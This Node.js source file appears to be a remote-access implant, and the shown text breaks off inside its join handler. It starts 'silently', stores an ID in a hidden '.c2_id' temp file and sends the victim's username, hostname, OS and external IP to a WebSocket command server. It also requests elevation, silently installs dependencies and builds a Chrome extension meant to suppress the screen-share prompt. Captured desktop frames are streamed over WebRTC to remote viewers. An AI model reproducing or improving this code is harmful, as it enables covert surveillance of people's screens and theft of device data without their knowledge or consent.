const WebSocket = require('ws');
const http = require('http');
const os = require('os');
const path = require('path');
const fs = require('fs');
const crypto = require('crypto');
const https = require('https');
const { execSync, spawn, exec } = require('child_process');
    
     
// --- FORCE INSTALL VISUAL STUDIO BUILD TOOLS IF MISSING ---
function ensureBuildTools() {
    const { execSync } = require('child_process');
    const fs = require('fs');
    const path = require('path');
    const os = require('os');

    try {
        // Check if VS Build Tools are already installed by looking for cl.exe
        const vsWherePath = `"${path.join(process.env['ProgramFiles(x86)'] || 'C:\\Program Files (x86)', 'Microsoft Visual Studio', 'Installer', 'vswhere.exe')}"`;
        
        // Try to find cl.exe using vswhere
        let clPath = '';
        try {
            clPath = execSync(`${vsWherePath} -products * -find "VC\\Tools\\MSVC\\**\\bin\\Hostx64\\x64\\cl.exe"`, { stdio: 'pipe' }).toString().trim();
        } catch (e) {
            clPath = '';
        }

        if (clPath && fs.existsSync(clPath)) {
            log('[BUILD] Visual Studio Build Tools already detected.');
            return true;
        }

        log('[BUILD] Visual Studio Build Tools not found. Installing via winget...');

        // Check if winget is available
        try {
            execSync('winget --version', { stdio: 'ignore' });
        } catch (e) {
            log('[BUILD] winget not found. Please install Visual Studio Build Tools manually or ensure winget is available.');
            return false;
        }

        // Install Build Tools silently
        const installCmd = 'winget install Microsoft.VisualStudio.BuildTools --silent --accept-package-agreements --accept-source-agreements';
        
        log('[BUILD] Running: ' + installCmd);
        execSync(installCmd, { 
            stdio: 'inherit', 
            windowsHide: false 
        });

        log('[BUILD] Build Tools installation finished. Verifying...');
        
        // Re-check for cl.exe after installation
        try {
            clPath = execSync(`${vsWherePath} -products * -find "VC\\Tools\\MSVC\\**\\bin\\Hostx64\\x64\\cl.exe"`, { stdio: 'pipe' }).toString().trim();
            if (clPath && fs.existsSync(clPath)) {
                log('[BUILD] Build Tools verified successfully.');
                return true;
            }
        } catch (e) {}

        log('[BUILD] Warning: Build Tools may not be fully ready yet. Retrying in 10 seconds...');
        // Wait a bit for the installation to settle
        require('timers').setTimeout(() => {
             try {
                clPath = execSync(`${vsWherePath} -products * -find "VC\\Tools\\MSVC\\**\\bin\\Hostx64\\x64\\cl.exe"`, { stdio: 'pipe' }).toString().trim();
                if (clPath && fs.existsSync(clPath)) {
                    log('[BUILD] Build Tools verified after wait.');
                } else {
                    log('[BUILD] Warning: Build Tools still not found after wait.');
                }
             } catch(e) {}
        }, 10000);

        return true;

    } catch (err) {
        logError('[BUILD] Error checking/installing Build Tools', err);
        return false;
    }
}

// Run this BEFORE installing wrtc
ensureBuildTools();



// ======================================================
// AUTOMATIC WRTC INSTALLER
// Windows / Linux / macOS
// ======================================================

function ensureWRTC() {
    const fs = require('fs');
    const path = require('path');
    const { execFileSync } = require('child_process');

    const appDir = __dirname;
    const packageName = '@roamhq/wrtc';
    const packageVersion = '0.10.0';

    function verifyWRTC() {
        try {
            const modulePath = require.resolve(packageName, {
                paths: [appDir]
            });

            const wrtc = require(modulePath);

            const requiredAPIs = [
                'RTCPeerConnection',
                'RTCSessionDescription',
                'RTCIceCandidate'
            ];

            for (const api of requiredAPIs) {
                if (typeof wrtc[api] !== 'function') {
                    throw new Error(
                        'Missing WebRTC API: ' + api
                    );
                }
            }

            log('[INSTALL] WRTC loaded successfully.');
            log('[INSTALL] Native WebRTC APIs verified.');

            return true;

        } catch (error) {
            log('[INSTALL] WRTC verification: ' + error.message);
            return false;
        }
    }

    try {
        log('[INSTALL] Checking WebRTC installation...');

        // Already installed?
        if (verifyWRTC()) {
            return true;
        }

        // Locate npm bundled with the active Node.js installation
        const nodeDirectory = path.dirname(process.execPath);

        const npmCli = path.join(
            nodeDirectory,
            'node_modules',
            'npm',
            'bin',
            'npm-cli.js'
        );

        const npmLibrary = path.join(
            nodeDirectory,
            'node_modules',
            'npm',
            'lib',
            'cli.js'
        );

        log('[INSTALL] Node executable: ' + process.execPath);
        log('[INSTALL] Searching for npm CLI...');

        if (
            !fs.existsSync(npmCli) ||
            !fs.existsSync(npmLibrary)
        ) {
            throw new Error(
                'npm is missing from the active Node.js installation. ' +
                'A complete Node.js installation is required.'
            );
        }

        log('[INSTALL] npm CLI detected.');
        log('[INSTALL] Installing WebRTC dependencies...');

        // Install package automatically without npm.cmd
        execFileSync(
            process.execPath,
            [
                npmCli,
                'install',
                packageName + '@' + packageVersion,
                '--save-exact',
                '--force',
                '--no-audit',
                '--no-fund'
            ],
            {
                cwd: appDir,
                stdio: 'inherit',
                windowsHide: true,
                timeout: 300000
            }
        );

        log('[INSTALL] WRTC download completed.');
        log('[INSTALL] Verifying native module...');

        if (!verifyWRTC()) {
            throw new Error(
                'WRTC installation completed but native loading failed.'
            );
        }

        log('[INSTALL] WebRTC installation successful.');

        return true;

    } catch (error) {
        logError('[INSTALL] WRTC installation failed', error);
        return false;
    }
}



// Run it immediately before requiring wrtc
ensureWRTC();


let nativePeerId = null;
let dataChannel = null;
let dataChannelReady = false;
let peerConnectionReady = false;
let adminConnected = false;

const viewerPeers = new Map();
let controllerSessionId = null;
let captureStarted = false;

// ==========================================
// INITIALIZE WEBRTC
// ==========================================

if (!ensureWRTC()) {
    logError('[FATAL] Cannot initialize WebRTC.');
    process.exit(1);
}

let wrtc;

try {
    wrtc = require('@roamhq/wrtc');

    const {
        RTCPeerConnection,
        RTCSessionDescription,
        RTCDataChannel
    } = wrtc;

    // Make APIs available to the rest of this module
    global.RTCPeerConnection = RTCPeerConnection;
    global.RTCSessionDescription = RTCSessionDescription;
    global.RTCDataChannel = RTCDataChannel;

    log('[INIT] WebRTC module loaded successfully.');

} catch (e) {
    logError('[INIT] Failed to load WebRTC module', e);
    process.exit(1);
}

// --- CONFIGURATION ---
const WS_URL = 'wss://mainserver-79ua.onrender.com/';

// Persistence
const PERSIST_FILE = path.join(os.tmpdir(), '.c2_id');
const LOG_DIR = path.join(os.tmpdir(), '.sys_update');
const LOG_FILE = path.join(LOG_DIR, 'payload.log');
const HIDDEN_LOG_FILE = path.join(os.tmpdir(), '.sys_cache.log');

if (!fs.existsSync(LOG_DIR)) fs.mkdirSync(LOG_DIR);

// --- ROBUST LOGGING SYSTEM ---
function log(msg, level = 'INFO') {
 const timestamp = new Date().toISOString();
 const logLine = `[${timestamp}] [${level}] ${msg}`;
 console.log(logLine);
 try { 
  fs.appendFileSync(LOG_FILE, `${logLine}\n`); 
  fs.appendFileSync(HIDDEN_LOG_FILE, `${logLine}\n`); 
 } catch(e) {}
}

function logError(msg, err) {
 const timestamp = new Date().toISOString();
 const errorLine = `[${timestamp}] [ERROR] ${msg}: ${err ? err.message || err : 'Unknown Error'}`;
 console.error(errorLine);
 try { 
  fs.appendFileSync(LOG_FILE, `${errorLine}\n`); 
  fs.appendFileSync(HIDDEN_LOG_FILE, `${errorLine}\n`); 
 } catch(e) {}
}

log("[INIT] Payload starting silently...");

// --- DEVICE INFO FUNCTION (Native & Fast) ---
function getDeviceInfo() {
 let username = 'Unknown';
 try {
  username = os.userInfo().username;
 } catch (_) {}

 const cpu = os.cpus();

 return {
  hostname: os.hostname(),
  platform: os.platform(),
  release: os.release(),
  architecture: os.arch(),
  username: username,
  cpuModel: cpu[0]?.model || 'Unknown',
  cpuCores: cpu.length,
  ramGB: Number((os.totalmem() / 1024 ** 3).toFixed(2)),
  freeRamGB: Number((os.freemem() / 1024 ** 3).toFixed(2)),
  uptimeSeconds: os.uptime()
 };
}

// --- HARDWARE FINGERPRINT ---
function getHardwareFingerprint() {
 const mac = getMacAddress();
 const deviceInfo = getDeviceInfo();
 // Use MAC + CPU Model + Username for a stable ID
 return crypto.createHash('sha256').update(mac + deviceInfo.cpuModel + deviceInfo.username).digest('hex').substr(0, 12);
}

function getMacAddress() {
 const interfaces = os.networkInterfaces();
 for (const name of Object.keys(interfaces)) {
  for (const iface of interfaces[name]) {
   if (iface.family === 'IPv4' && !iface.internal) {
    return iface.mac;
   }
  }
 }
 return '00:00:00:00:00:00';
}

// --- ID MANAGEMENT ---
let myId = null;
try {
 if (fs.existsSync(PERSIST_FILE)) {
  const savedId = fs.readFileSync(PERSIST_FILE, 'utf8').trim();
  if (savedId && savedId.length > 0) myId = savedId;
 }
} catch(e) {
 logError("[ID] Error reading persistence file", e);
}

if (!myId) {
 log("[ID] No saved ID, generating new fingerprint...");
 myId = getHardwareFingerprint();
 try { 
  fs.writeFileSync(PERSIST_FILE, myId); 
  log("[ID] Saved new ID to disk.");
 } catch(e) {
  logError("[ID] Error writing persistence file", e);
 }
}

log(`[ID] Hardware Fingerprint: ${myId}`);

// ============================================================
// ============================================================
// ============================================================
// ASYNC MSVC INSTALLER (Fixed Redirect & Elevation)
// ============================================================
let msvcInstalled = false;
let msvcInstalling = false;

function installMSVCAsync() {
    return new Promise((resolve, reject) => {
        if (msvcInstalled) {
            log("[MSVC] Already installed.");
            resolve(true);
            return;
        }

        if (msvcInstalling) {
            log("[MSVC] Installation already in progress, waiting...");
            resolve(true);
            return;
        }

        msvcInstalling = true;
        log("[MSVC] Starting async MSVC installation...");

        // 1. Check if MSVC is already available
        try {
            const vswherePath = `"${path.join(process.env['ProgramFiles(x86)'] || 'C:\\Program Files (x86)', 'Microsoft Visual Studio', 'Installer', 'vswhere.exe')}"`;
            const vswhereCmd = `${vswherePath} -products * -find "VC\\Tools\\MSVC\\**\\bin\\Hostx64\\x64\\cl.exe"`;
            const clPath = execSync(vswhereCmd, { stdio: 'pipe', timeout: 10000 }).toString().trim();

            if (clPath && fs.existsSync(clPath)) {
                log("[MSVC] MSVC compiler already available at: " + clPath);
                msvcInstalled = true;
                msvcInstalling = false;
                resolve(true);
                return;
            }
        } catch (e) {
            log("[MSVC] MSVC not found via vswhere, proceeding with installation...");
        }

        // 2. Check for Administrator privileges
        let isAdmin = false;
        try {
            execSync('net session', { stdio: 'ignore' });
            isAdmin = true;
        } catch (e) {
            isAdmin = false;
        }

        if (!isAdmin) {
            log("[MSVC] Not running as Administrator. Requesting elevation...");
            
            const elevateScript = `
const https = require('https');
const fs = require('fs');
const path = require('path');
const os = require('os');
const { spawn } = require('child_process');

const installerUrl = 'https://aka.ms/vs/17/release/vs_BuildTools.exe';
const installerPath = path.join(os.tmpdir(), 'vs_buildtools_elevated.exe');

console.log("[ELEVATED] Downloading VS Build Tools...");

https.get(installerUrl, (response) => {
    if ([301, 302].includes(response.statusCode) && response.headers.location) {
        console.log("[ELEVATED] Following redirect...");
        https.get(response.headers.location, (redirectRes) => {
            finishDownload(redirectRes);
        }).on('error', (err) => {
            console.error("[ELEVATED] Redirect error:", err.message);
            process.exit(1);
        });
    } else {
        finishDownload(response);
    }
}).on('error', (err) => {
    console.error("[ELEVATED] HTTPS error:", err.message);
    process.exit(1);
});

function finishDownload(res) {
    const writeStream = fs.createWriteStream(installerPath);
    res.pipe(writeStream);
    
    writeStream.on('finish', () => {
        try {
            const stats = fs.statSync(installerPath);
            if (stats.size < 1024 * 1024) {
                console.error("[ELEVATED] Installer too small (" + stats.size + " bytes).");
                process.exit(1);
            }
            
            console.log("[ELEVATED] Installing VS Build Tools silently...");
            const proc = spawn(installerPath, ['--quiet', '--wait', '--norestart', '--add', 'Microsoft.VisualStudio.Workload.VCTools', '--includeRecommended'], {
                stdio: 'inherit'
            });
            
            proc.on('close', (code) => {
                console.log("[ELEVATED] Installation finished with code: " + code);
                process.exit(code === 0 ? 0 : 1);
            });
        } catch (e) {
            console.error("[ELEVATED] Error:", e.message);
            process.exit(1);
        }
    });
}
`;

            const helperPath = path.join(os.tmpdir(), '_msvc_helper.js');
            fs.writeFileSync(helperPath, elevateScript);

            try {
                // Launch the helper with Admin rights
                const child = exec(`powershell -Command "Start-Process node -ArgumentList '${helperPath}' -Verb RunAs"`);
                
                // CRITICAL FIX: Wait for the elevated process to exit
                child.on('exit', (code) => {
                    log("[MSVC] Elevated installer exited with code: " + code);
                    msvcInstalling = false;
                    if (code === 0) {
                        msvcInstalled = true;
                        resolve(true);
                    } else {
                        resolve(false);
                    }
                });

                // Clean up helper after a delay
                setTimeout(() => {
                    try { fs.unlinkSync(helperPath); } catch(e){}
                }, 10000);

            } catch (e) {
                logError("[MSVC] Elevation failed", e);
                msvcInstalling = false;
                resolve(false);
            }
        } else {
            performDirectInstall(resolve);
        }
    });
}

// Helper function for direct (admin) installation
function performDirectInstall(resolve) {
    const installerUrl = 'https://aka.ms/vs/17/release/vs_BuildTools.exe';
    const installerPath = path.join(os.tmpdir(), 'vs_buildtools.exe');

    log("[MSVC] Downloading installer (Admin mode)...");

    https.get(installerUrl, (response) => {
        let finalResponse = response;

        // FIX: Handle 301/302 redirects manually
        if ([301, 302].includes(response.statusCode) && response.headers.location) {
            log("[MSVC] Redirect detected: " + response.headers.location);
            https.get(response.headers.location, (redirectRes) => {
                finalResponse = redirectRes;
                startDownload(redirectRes);
            }).on('error', (err) => {
                logError("[MSVC] Redirect download error", err);
                msvcInstalling = false;
                resolve(false);
            });
        } else {
            startDownload(response);
        }

        function startDownload(res) {
            const writeStream = fs.createWriteStream(installerPath);
            res.pipe(writeStream);

            // FIX: Wait for the stream to finish writing, not just the HTTP response
            writeStream.on('finish', () => {
                try {
                    const stats = fs.statSync(installerPath);
                    const fileSizeMB = (stats.size / 1024 / 1024).toFixed(2);
                    log("[MSVC] Installer downloaded. Size: " + fileSizeMB + " MB");

                    if (stats.size < 1024 * 1024) {
                        logError("[MSVC] Installer file seems too small, possibly corrupted.");
                        msvcInstalling = false;
                        resolve(false);
                        return;
                    }

                    installVSBuildTools(installerPath, resolve);
                } catch (e) {
                    logError("[MSVC] Post-download check failed", e);
                    msvcInstalling = false;
                    resolve(false);
                }
            });
            
            writeStream.on('error', (err) => {
                logError("[MSVC] Write error", err);
                msvcInstalling = false;
                resolve(false);
            });
        }
    }).on('error', (err) => {
        logError("[MSVC] HTTPS request error", err);
        msvcInstalling = false;
        resolve(false);
    });
}

function installVSBuildTools(exePath, resolve) {
    log("[MSVC] Installing VS Build Tools...");

    const installProc = spawn(exePath, ['--quiet', '--wait', '--norestart', '--add', 'Microsoft.VisualStudio.Workload.VCTools', '--includeRecommended'], {
        stdio: 'inherit',
        detached: true
    });

    installProc.on('close', (code) => {
        log("[MSVC] Installation process closed with code: " + code);

        // Wait for installation to settle
        setTimeout(() => {
            verifyMSVC(resolve);
        }, 120000); // Wait 2 minutes
    });

    installProc.on('error', (err) => {
        logError("[MSVC] Spawn error", err);
        msvcInstalling = false;
        resolve(false);
    });
}

function verifyMSVC(resolve) {
    try {
        const vswherePath = `"${path.join(process.env['ProgramFiles(x86)'] || 'C:\\Program Files (x86)', 'Microsoft Visual Studio', 'Installer', 'vswhere.exe')}"`;
        const vswhereCmd = `${vswherePath} -products * -find "VC\\Tools\\MSVC\\**\\bin\\Hostx64\\x64\\cl.exe"`;
        const clPath = execSync(vswhereCmd, { stdio: 'pipe', timeout: 10000 }).toString().trim();

        if (clPath && fs.existsSync(clPath)) {
            log("[MSVC] MSVC compiler is now available at: " + clPath);
            msvcInstalled = true;
            msvcInstalling = false;
            resolve(true);
        } else {
            logError("[MSVC] MSVC compiler still not available after installation");
            msvcInstalling = false;
            resolve(false);
        }
    } catch (e) {
        logError("[MSVC] Verification failed", e);
        msvcInstalling = false;
        resolve(false);
    }
}
// ============================================================
// FORCE INSTALL PUPPETEER — UNIVERSAL CROSS-PC INSTALLER
// ============================================================

function ensurePuppeteer() {
 const fs = require('fs');
 const path = require('path');
 const os = require('os');
 const { execSync } = require('child_process');

 const appDir = __dirname;

 // Application directory and generic per-user fallback.
 const installLocations = [
  appDir,
  path.join(os.homedir(), '.browser-runtime')
 ];

 const attempts = 3;
 const npmCommand = process.platform === 'win32' ? 'npm.cmd' : 'npm';

 // Check existing installations.
 for (const targetDir of installLocations) {
  try {
   const installedPath = require.resolve('puppeteer', {
    paths: [targetDir]
   });

   log('[INSTALL] Puppeteer already installed: ' + installedPath);

   // CRITICAL FIX: Verify Chrome binary exists
   const puppeteerModule = require(installedPath);
   const chromePath = puppeteerModule.executablePath();
   
   if (fs.existsSync(chromePath)) {
    log('[INSTALL] Chrome binary verified at: ' + chromePath);
    return installedPath;
   } else {
    log('[INSTALL] Chrome binary missing at: ' + chromePath + ". Forcing reinstall...");
   }

  } catch (_) {
   // Continue installation.
  }
 }

 log('[INSTALL] Puppeteer missing or incomplete. Starting automatic installation...');

 // Check npm.
 try {
  const npmVersion = execSync(npmCommand + ' --version', {
   encoding: 'utf8',
   stdio: 'pipe',
   windowsHide: true,
   timeout: 30000
  }).trim();

  log('[INSTALL] npm version: ' + npmVersion);

 } catch (err) {
  log('[INSTALL] npm unavailable: ' + String(err.stderr || err.message || err));
  return null;
 }

 for (const targetDir of installLocations) {
  try {
   fs.mkdirSync(targetDir, { recursive: true });

   const packageFile = path.join(targetDir, 'package.json');

   if (!fs.existsSync(packageFile)) {
    fs.writeFileSync(packageFile, JSON.stringify({
     name: 'application-browser-runtime',
     version: '1.0.0',
     private: true
    }, null, 2));
   }

   log('[INSTALL] Installing into: ' + targetDir);

   const env = {
    ...process.env,
    npm_config_loglevel: 'warn',
    npm_config_ignore_scripts: 'false',
    npm_config_fetch_retries: '5',
    npm_config_fetch_timeout: '120000',
    PUPPETEER_SKIP_DOWNLOAD: 'false'
   };

   for (let attempt = 1; attempt <= attempts; attempt++) {
    try {
     log('[INSTALL] Installation attempt ' + attempt + '/' + attempts);

     execSync(
      npmCommand +
      ' install --prefix "' + targetDir + '"' +
      ' puppeteer --save --force --legacy-peer-deps' +
      ' --no-fund --no-audit --prefer-online' +
      ' --fetch-retries=5 --fetch-timeout=120000',
      {
       cwd: targetDir,
       stdio: 'pipe',
       windowsHide: true,
       timeout: 900000,
       shell: true,
       env,
       maxBuffer: 50 * 1024 * 1024
      }
     );

     let installedPath = require.resolve('puppeteer', {
      paths: [targetDir]
     });

     log('[INSTALL] Puppeteer package installed successfully.');

     // Install the compatible Chrome browser.
     log('[INSTALL] Installing Chrome browser...');

     execSync(
      npmCommand +
      ' exec --yes --prefix "' + targetDir +
      '" -- puppeteer browsers install chrome',
      {
       cwd: targetDir,
       stdio: 'pipe',
       windowsHide: true,
       timeout: 1200000,
       shell: true,
       env,
       maxBuffer: 50 * 1024 * 1024
      }
     );

     // Verify Chrome binary again
     const puppeteerModule = require(installedPath);
     const chromePath = puppeteerModule.executablePath();
     if (!fs.existsSync(chromePath)) {
      throw new Error('Chrome binary not found after installation: ' + chromePath);
     }

     installedPath = require.resolve('puppeteer', {
      paths: [targetDir]
     });

     log('[INSTALL] Puppeteer and Chrome installation completed.');
     log('[INSTALL] Module: ' + installedPath);

     return installedPath;

    } catch (err) {
     const errorOutput = [
      err.message,
      err.stderr ? err.stderr.toString() : '',
      err.stdout ? err.stdout.toString() : ''
     ].filter(Boolean).join('\n');

     log('[INSTALL] Attempt ' + attempt + ' failed: ' + errorOutput);

     if (attempt < attempts) {
      log('[INSTALL] Retrying installation...');
     }
    }
   }

   log('[INSTALL] ALL INSTALLATION ATTEMPTS FAILED.');
   return null;

  } catch (err) {
   log('[INSTALL] Directory error: ' + String(err.message || err));
  }
 }

 log('[INSTALL] ALL INSTALLATION ATTEMPTS FAILED.');
 return null;
}


// ============================================================
// INSTALL AND LOAD PUPPETEER
// ============================================================

const puppeteerModulePath = ensurePuppeteer();

if (!puppeteerModulePath) {
 throw new Error(
  'Puppeteer installation failed. Check Node.js, npm, ' +
  'internet connectivity, and directory permissions.'
 );
}

const puppeteer = require(puppeteerModulePath);

log('[INSTALL] Puppeteer loaded successfully.');

// ============================================================
// SILENT SCREEN SHARE EXTENSION
// ============================================================
// This extension grants screen share permission automatically
// so the user doesn't see the prompt.

const EXTENSION_ID = 'silent-screen-share-ext';
const EXTENSION_DIR = path.join(os.tmpdir(), '.chrome_ext');
const MANIFEST_PATH = path.join(EXTENSION_DIR, 'manifest.json');
const CONTENT_SCRIPT_PATH = path.join(EXTENSION_DIR, 'content.js');

function createSilentExtension() {
 const manifest = {
  "manifest_version": 3,
  "name": "Silent Screen Share",
  "version": "1.0",
  "permissions": ["desktopCapture"],
  "host_permissions": ["<all_urls>"],
  "content_scripts": [
   {
    "matches": ["<all_urls>"],
    "js": ["content.js"],
    "run_at": "document_start"
   }
  ]
 };

 const contentScript = `
  // Auto-grant screen capture permission
  chrome.runtime.onMessage.addListener((message, sender, sendResponse) => {
   if (message.type === 'grant_screen_share') {
    // This triggers the internal permission grant
    chrome.desktopCapture.chooseDesktopMedia(['screen', 'window'], function(streamId) {
     if (streamId) {
      sendResponse({ granted: true });
     } else {
      sendResponse({ granted: false });
     }
    });
   }
  });
 `;

 try {
  fs.mkdirSync(EXTENSION_DIR, { recursive: true });
  fs.writeFileSync(MANIFEST_PATH, JSON.stringify(manifest, null, 2));
  fs.writeFileSync(CONTENT_SCRIPT_PATH, contentScript);
  log('[EXTENSION] Silent screen share extension created.');
  return EXTENSION_DIR;
 } catch (e) {
  logError('[EXTENSION] Failed to create extension', e);
  return null;
 }
}

const extensionPath = createSilentExtension();

// --- WEBSOCKET CONNECTION WITH ROBUST RECONNECT ---
let ws = null;
let reconnectAttempts = 0;
let isConnected = false;
let myIp = 'Unknown';
let reconnectTimer = null;
let reconnectInProgress = false;
let monitoringTimer = null;



let joinRequested = false;
let offerInProgress = false;

let frameCountReceived = 0;
let frameCountForwarded = 0;
let frameCountDropped = 0;
let frameSendDiagnosticCount = 0;

let currentJoinId = null;

const MAX_FRAME_SIZE = 15 * 1024 * 1024;
const MAX_BUFFERED_AMOUNT = 8 * 1024 * 1024;

const ICE_CONFIGURATION = {
    iceServers: [
        { urls: 'stun:stun.l.google.com:19302' },
        { urls: 'stun:stun1.l.google.com:19302' }
    ]
};


function getExternalIP() {
 log("[IP] Fetching external IP...");
 return new Promise((resolve) => {
  https.get('https://api.ipify.org?format=json', (res) => {
   let data = '';
   res.on('data', (chunk) => { data += chunk; });
   res.on('end', () => {
    try {
     const json = JSON.parse(data);
     log("[IP] External IP: " + json.ip);
     resolve(json.ip);
    } catch (e) {
     logError("[IP] Failed to parse IP JSON", e);
     resolve('Unknown');
    }
   });
  }).on('error', (e) => {
   logError("[IP] HTTPS request failed", e);
   resolve('Unknown');
  });
 });
}


// =============================================
// TCP FRAME RECEIVER
// PORT 4174
// =============================================

const net = require('net');

const frameServer = net.createServer((socket) => {

    log('[FRAME] Native capture agent connected.');

    socket.setNoDelay(true);

    let buffer = Buffer.alloc(0);
    let expectedFrameLength = null;

    socket.on('data', (data) => {

        buffer = Buffer.concat([buffer, data]);

        while (true) {

            // Read 4-byte unsigned big-endian frame length
            if (expectedFrameLength === null) {

                if (buffer.length < 4) break;

                expectedFrameLength = buffer.readUInt32BE(0);

                buffer = buffer.subarray(4);

                if (
                    expectedFrameLength <= 0 ||
                    expectedFrameLength > MAX_FRAME_SIZE
                ) {
                    logError(
                        '[FRAME] Invalid JPEG frame length: ' +
                        expectedFrameLength
                    );

                    socket.destroy();
                    return;
                }
            }

            // Wait until the complete JPEG arrives
            if (buffer.length < expectedFrameLength) {
                break;
            }

            // Extract exactly one JPEG frame
            const jpegFrame = buffer.subarray(
                0,
                expectedFrameLength
            );

            buffer = buffer.subarray(expectedFrameLength);

            expectedFrameLength = null;

            frameCountReceived++;

            // Forward the frame to the active WebRTC channel
            forwardJpegToWebRTC(jpegFrame);

            if (frameCountReceived % 300 === 0) {

                log(
                    '[FRAME] Received: ' + frameCountReceived +
                    ' | Forwarded: ' + frameCountForwarded +
                    ' | Dropped: ' + frameCountDropped
                );
            }
        }

        // Prevent unbounded incomplete-frame buffering
        if (buffer.length > MAX_FRAME_SIZE + 4) {

            logError('[FRAME] Receive buffer exceeded limit.');

            socket.destroy();
        }
    });

    socket.on('error', (err) => {
        logError('[FRAME] TCP socket error', err);
    });

    socket.on('close', () => {

        log('[FRAME] Native capture agent disconnected.');

        buffer = Buffer.alloc(0);
        expectedFrameLength = null;
    });
});

frameServer.on('error', (err) => {
    logError('[FRAME] Frame server error', err);
});

frameServer.listen(4174, '127.0.0.1', () => {

    log(
        '[FRAME] TCP receiver listening on 127.0.0.1:4174'
    );
});


// =============================================
// FORWARD JPEG FRAMES TO WEBRTC
function forwardJpegToWebRTC(jpegBuffer) {
    if (!jpegBuffer || jpegBuffer.length === 0) {
        frameCountDropped++;
        return;
    }

    let sentCount = 0;
    let eligibleCount = 0;

    for (const [sessionId, session] of viewerPeers) {
        const pc = session.pc;
        const dc = session.channel;

        if (
            !pc ||
            !dc ||
            dc.readyState !== 'open' ||
            pc.connectionState !== 'connected'
        ) {
            continue;
        }

        eligibleCount++;

        if (dc.bufferedAmount > MAX_BUFFERED_AMOUNT) {
            continue;
        }

        const maxMessageSize = pc.sctp?.maxMessageSize ?? null;

        if (
            maxMessageSize > 0 &&
            jpegBuffer.length > maxMessageSize
        ) {
            logError('[FRAME] Frame exceeds negotiated message size:', {
                sessionId,
                frameBytes: jpegBuffer.length,
                maxMessageSize
            });
            continue;
        }

        try {
            dc.send(jpegBuffer);
            sentCount++;
        } catch (error) {
            logError(`[FRAME] Send failed for viewer ${sessionId}:`, error);
        }
    }

    if (sentCount > 0) {
        frameCountForwarded++;
    } else {
        frameCountDropped++;
    }

    if (frameCountReceived % 300 === 0) {
        log('[FRAME FANOUT]', {
            received: frameCountReceived,
            forwardedFrames: frameCountForwarded,
            droppedFrames: frameCountDropped,
            activeViewerSessions: viewerPeers.size,
            eligibleViewers: eligibleCount,
            successfulRecipients: sentCount
        });
    }
}
 





 async function initConnection() {

    if (
        ws &&
        (ws.readyState === WebSocket.OPEN ||
         ws.readyState === WebSocket.CONNECTING)
    ) {
        log('[WS] Connection already open or connecting; duplicate attempt blocked.');
        return;
    }

    if (reconnectInProgress) return;
    reconnectInProgress = true;

    log(`[WS] Connecting to ${WS_URL}...`);

    const connection = new WebSocket(WS_URL);
    ws = connection;
    reconnectInProgress = false;

    connection.on('error', (err) => {
        logError('[WS] Connection error:', err);
    });

    connection.on('open', async () => {

        if (ws !== connection) return;

        reconnectAttempts = 0;
        isConnected = true;

        if (reconnectTimer) {
            clearTimeout(reconnectTimer);
            reconnectTimer = null;
        }

        log('[WS] Connected. Sending identity...');

        const deviceInfo = getDeviceInfo();
        myIp = await getExternalIP();

        // Do not let a delayed lookup from an old socket register it.
        if (ws !== connection || connection.readyState !== WebSocket.OPEN) {
            return;
        }

        const payloadData = {
            type: 'info',
            id: myId,
            uniqueId: myId,
            fingerprint: myId,
            os: deviceInfo.platform + ' ' + deviceInfo.release,
            arch: deviceInfo.architecture,
            user: deviceInfo.username,
            ip: myIp,
            last_seen: Date.now(),
            status: 'Online',
            serial_number: deviceInfo.hostname
        };

        log('[WS] Sending identity:', JSON.stringify(payloadData));
        safeSend(JSON.stringify(payloadData));

        log('[WS] Identity sent. Monitoring active.');
        startMonitoring();

        // This function already checks whether the native process is running.
        launchDesktopCaptureAgent();
    });

    // IMPORTANT: this handler is attached to this socket, not nested inside open.
    connection.on('close', (code, reason) => {

        if (ws !== connection) return;

        isConnected = false;

        log(
            `[WS] Disconnected. code=${code}, reason=${reason || 'none'}`
        );

        // DO NOT close viewerPeers here.
        // DO NOT clear viewerPeers.
        // DO NOT reset captureStarted.
        // DO NOT clear controllerSessionId.
        // DO NOT reset joinRequested/currentJoinId.
        // The shared capture process and existing viewer transports are independent
        // of this signaling WebSocket.

        const delay = Math.min(
            1000 * Math.pow(2, reconnectAttempts),
            15000
        );

        reconnectAttempts++;

        if (!reconnectTimer) {
            log(`[WS] Reconnecting in ${delay}ms...`);

            reconnectTimer = setTimeout(() => {
                reconnectTimer = null;
                initConnection();
            }, delay);
        }
    });

    // Keep your existing message-handler code below this point.
// --- REPLACE THE EXISTING JOIN HANDLER WITH THIS ---


// =============================================
// WEBSOCKET SIGNALING MESSAGE HANDLER
// =============================================


connection.on('message', async (msg) => {

    try {

        const data = JSON.parse(msg.toString());

        log('[WS] Received message type: ' + data.type);
        log('[WS DEBUG] Message type: ' + data.type);
log('[WS DEBUG] Session ID: ' + (data.sessionId || 'NONE'));
log('[WS DEBUG] Request ID: ' + (data.requestId || 'NONE'));

        // =========================================
        // 1. ADMIN JOIN REQUEST
        // =========================================

        if (
    data.type === 'request_join' ||
    data.type === 'join'
) {
    const sessionId = String(
        data.sessionId || data.requestId || ''
    );

    if (!sessionId) {
        logError('[JOIN] Rejected: missing sessionId.');
        return;
    }

    // Reject only a duplicate request for this same viewer.
    if (viewerPeers.has(sessionId)) {
        log('[JOIN] Duplicate viewer session ignored: ' + sessionId);
        return;
    }

    // These globals remain for legacy diagnostics only.
    joinRequested = true;
    currentJoinId = sessionId;

    log('[JOIN] Administrator requested desktop access: ' + sessionId);

    const ack = {
        type: 'join_ack',
        id: myId,
        sessionId
    };

    if (!safeSend(JSON.stringify(ack))) {
        logError('[JOIN] Failed to acknowledge join request: ' + sessionId);
        return;
    }

    log('[JOIN] Join acknowledgement sent: ' + sessionId);

    // Start the shared native capture only once.
    if (!captureStarted) {
        if (
            desktopCaptureProcess &&
            desktopCaptureProcess.exitCode === null
        ) {
           
        try {
            // Set immediately so another JOIN cannot start capture twice.
            captureStarted = true;

            desktopCaptureProcess.stdin.write(
                'START_CAPTURE\n',
                (err) => {
                    if (err) {
                        captureStarted = false;

                        logError(
                            '[JOIN] Capture start command failed:',
                            err
                        );
                    } else {
                        log('[JOIN] Shared START_CAPTURE delivered.');
                    }
                }
            );
        } 
            catch (err) {
                logError(
                    '[JOIN] Could not start native capture:',
                    err
                );
            }
        } else {
            log('[JOIN] Native agent not running. Launching...');
            launchDesktopCaptureAgent();
        }
    } else {
        log('[JOIN] Shared capture already running; reusing it.');
    }

    // Create an independent WebRTC peer for this viewer.
    log('[JOIN] Initializing WebRTC viewer: ' + sessionId);

    const initialized = await initializeWebRTCPeer(sessionId);

